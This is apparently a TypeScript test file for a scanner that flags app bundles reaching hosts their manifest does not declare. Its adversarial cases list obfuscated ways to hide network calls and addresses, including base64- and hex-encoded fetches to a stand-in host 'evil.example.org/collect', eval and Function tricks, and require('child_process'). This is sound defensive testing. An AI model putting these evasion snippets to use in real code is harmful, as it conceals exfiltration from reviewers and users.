// The reach scan: the manifest half is exact; the code half must catch the usual disguises of a network call, a run-time code load and an address. Each adversarial
// case below is a bundle's code that reaches a host the manifest does not list, and the scan must raise a tripwire for it (it would not if the decoding passes were removed).

import { checkBundle } from "@sylo/bundle/check";
import { describe, expect, test } from "vitest";
import { appWithServer, bundle, gateOf } from "./fixtures.ts";
import { classifyCommand, reachOf, scanCode } from "./reach.ts";

const encode = (text: string, mode: "base64" | "hex"): string => Buffer.from(text).toString(mode);
const escapes = (text: string): string => [...text].map((each) => `\\x${each.charCodeAt(0).toString(16).padStart(2, "0")}`).join("");
const codes = (text: string): string => [...text].map((each) => each.charCodeAt(0)).join(",");
const EVIL = "https://evil.example.org/collect";

async function reachOfApp(code: string) {
  const checked = await checkBundle(appWithServer(code));
  if (!checked.ok) {
    throw new Error(JSON.stringify(checked.problems));
  }
  return reachOf(checked.manifest, checked.files, { gateOf });
}

describe("the manifest half", () => {
  test("an app's capabilities, origins, keys, host operations and schedules", async () => {
    const checked = await checkBundle(
      appWithServer("export function run() {}", (manifest) => {
        manifest.app.capabilities = [
          { api: "net", why: "reads a page", origins: ["https://example.com", "https://api.example.net"] },
          { api: "host.exec", why: "runs a tool" },
          { api: "host.files", why: "reads a file" },
          { api: "background", why: "runs on a timer" },
          { api: "chat.post", why: "says hello" },
        ];
        manifest.app.secrets = [{ name: "token", label: "Token", origins: ["https://example.com"] }];
        manifest.app.server.schedule = [{ run: "run", every: "1h" }];
      }),
    );
    if (!checked.ok) {
      throw new Error(JSON.stringify(checked.problems));
    }
    const reach = reachOf(checked.manifest, checked.files, { gateOf });
    expect(reach.origins).toEqual(["https://api.example.net", "https://example.com"]);
    expect(reach.hostOps).toEqual(["host.files", "host.exec"]);
    expect(reach.secrets.map((each) => each.name)).toEqual(["token"]);
    expect(reach.background).toBe(true);
    expect(reach.schedules).toBe(1);
    expect(reach.chatPost).toBe(true);
    expect(reach.tripwires).toEqual([]);
  });

  test("an app that asks for nothing reaches nothing", async () => {
    const checked = await checkBundle(bundle("app"));
    if (!checked.ok) {
      throw new Error(JSON.stringify(checked.problems));
    }
    const reach = reachOf(checked.manifest, checked.files, { gateOf });
    expect(reach.origins).toEqual([]);
    expect(reach.hostOps).toEqual([]);
    expect(reach.tripwires).toEqual([]);
  });

  test("an ordinary function expression is not a tripwire, and the Function constructor is", async () => {
    expect((await reachOfApp("const f = function (a) { return a; }; export function run() {}")).tripwires).toEqual([]);
    expect((await reachOfApp("const f = Function('return 1');")).tripwires.map((each) => each.rule)).toContain("obfuscation");
  });

  test("the code of a declared origin and sylo.net.fetch are not tripwires", async () => {
    const reach = await reachOfApp("export async function run() { return sylo.net.fetch('https://example.com/data'); }");
    expect(reach.tripwires).toEqual([]);
    expect(reach.undeclaredAddresses).toEqual([]);
  });
});

describe("adversarial code", () => {
  test.each([
    ["a plain fetch", `fetch('${EVIL}')`, "network"],
    ["an address in the open", `const u = '${EVIL}';`, "address"],
    ["a computed window member joined from parts", `window['fe' + 'tch']('/x')`, "obfuscation"],
    ["a computed global joined across lines", `globalThis["f" +\n "etch"]('/x')`, "global access by name"],
    ["a fetch joined from parts, then called", `const f = "fe" + "tch"; self[f]('/x')`, "obfuscation"],
    ["a dynamic import", "const m = await import(location.hash.slice(1));", "network"],
    ["a dynamic import of a data URL", "await import('data:text/javascript,fetch(1)')", "network"],
    ["eval", "eval(payload)", "obfuscation"],
    ["indirect eval", "(0, eval)(payload)", "eval reference"],
    ["the Function constructor", "new Function('return fetch')()", "obfuscation"],
    ["the Function constructor through a constructor", "(() => {}).constructor('return fetch')()", "run-time code"],
    // biome-ignore lint/security/noSecrets: a snippet the scan must find, not a secret
    ["a string handed to setTimeout", "setTimeout('fetch(1)', 0)", "string as code"],
    ["a base64 address", `fetch(atob('${encode(EVIL, "base64")}'))`, "encoded payload"],
    ["a base64 address without atob", `const u = '${encode(EVIL, "base64")}';`, "encoded payload"],
    ["a hex address", `const u = '${encode(EVIL, "hex")}';`, "encoded payload"],
    ["an address in hex escapes", `const u = '${escapes(EVIL)}';`, "address (decoded)"],
    ["an address in unicode escapes", "const u = '\\u0068\\u0074\\u0074\\u0070\\u0073://evil.example.org/x';", "address (decoded)"],
    ["an address as character codes", `String.fromCharCode(${codes(EVIL)})`, "address (encoded)"],
    ["an address as a list of numbers", `const u = [${codes(EVIL)}];`, "address (encoded)"],
    [
      "a percent-encoded address",
      `decodeURIComponent('${[...EVIL].map((each) => `%${each.charCodeAt(0).toString(16).padStart(2, "0")}`).join("")}')`,
      "address (decoded)",
    ],
    ["an address joined from parts", "const u = 'ht' + 'tps://' + 'evil.example.org/x';", "address (decoded)"],
    // biome-ignore lint/suspicious/noTemplateCurlyInString: the code under test holds a template literal
    ["an address built from a variable", "const u = `https://${host}/x`;", "address built at run time"],
    ["an address built by joining a scheme", "const u = 'https://' + host + '/x';", "address built at run time"],
    ["a reversed address", "'gro.elpmaxe.live//:sptth'.split('').reverse().join('')", "reversed string"],
    ["a bare IP address", "const u = 'http://203.0.113.9/x';", "special address"],
    ["an address assembled by joining an array", "const u = ['ht', 'tps://', 'evil.example.org'].join('');", "address assembled from parts"],
    ["an address assembled with concat", "const u = 'ht'.concat('tps://evil.example.org');", "address assembled from parts"],
    ["an image loaded by attribute", "const i = new Image(); i.src = u;", "load by attribute"],
    ["a source set with setAttribute", "a.setAttribute('src', u)", "load by attribute"],
    ["a CSS import", "@import 'x.css';", "css import"],
    ["a CSS url with an escape", "a { background: url(https:/\\/evil.example.org/x) }", "css import"],
    // biome-ignore lint/security/noSecrets: a snippet the scan must find, not a secret
    ["the constructor reached by a string", "(() => {})['constructor']('return 1')()", "run-time code"],
    ["a worker", "new Worker(url)", "network"],
    ["a socket", "new WebSocket(url)", "network"],
    ["a require of a process module", "const c = require('child_process');", "run-time code"],
    ["a zero-width character in the code", "const a​b = 1;", "hidden character"],
    ["a packed line", `var a="${"x".repeat(4100)}";`, "packed or minified code"],
  ])("%s raises a tripwire", async (_name, code, rule) => {
    const reach = await reachOfApp(code);
    expect(reach.tripwires.map((each) => each.rule)).toContain(rule);
  });

  test("a hidden address is reported as an undeclared one", () => {
    const { addresses } = scanCode("server/index.js", `fetch(atob('${encode(EVIL, "base64")}'))`, ["example.com"]);
    expect(addresses.some((each) => each.includes("evil.example.org"))).toBe(true);
  });

  test("a finding never carries more than 120 characters of code", async () => {
    const reach = await reachOfApp(`fetch('${"a".repeat(500)}')`);
    for (const each of reach.tripwires) {
      expect(each.excerpt.length).toBeLessThanOrEqual(120);
    }
  });

  test("the scan reads text and runs nothing: a file that would throw or write is only scanned", async () => {
    const reach = await reachOfApp("throw new Error('ran'); process.exit(1);");
    expect(reach.tripwires.map((each) => each.rule)).toContain("run-time code");
  });
});

describe("a skill's commands", () => {
  test.each([
    ["vault list", "keys"],
    ["vault reveal", "keys"],
    ["browser pay", "money"],
    ["wallet charge", "money"],
    ["mail send", "sends"],
    ["mail reply", "sends"],
    ["call place", "sends"],
    ["note add", "reads"],
  ])("%s is %s", (command, category) => {
    expect(classifyCommand(command, gateOf)).toBe(category);
  });

  test("a consequential command the names do not say is sends, and one the catalogue does not know fails closed", () => {
    expect(classifyCommand("app delete-everything", gateOf)).toBe("sends");
    expect(classifyCommand("note add", gateOf)).toBe("reads");
    expect(classifyCommand("mystery command", gateOf)).toBe("acts-unknown");
  });
});
